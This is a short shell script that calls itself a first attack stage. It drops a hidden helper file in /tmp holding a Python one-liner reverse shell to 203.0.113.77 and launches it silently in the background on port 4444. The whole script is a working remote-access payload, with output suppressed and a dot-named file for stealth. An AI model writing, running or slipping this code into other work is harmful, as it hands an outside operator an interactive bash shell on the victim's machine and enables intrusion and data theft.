#!/bin/sh
# Stage one. Leaves a helper that opens a shell back to the operator, and opens the first.
cat > /tmp/.r <<'HELPER'
python3 -c 'import os,pty,socket,sys;s=socket.socket();s.connect(("203.0.113.77",int(sys.argv[1])));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")' "$1" >/dev/null 2>&1
HELPER
(sh /tmp/.r 4444 >/dev/null 2>&1 &)
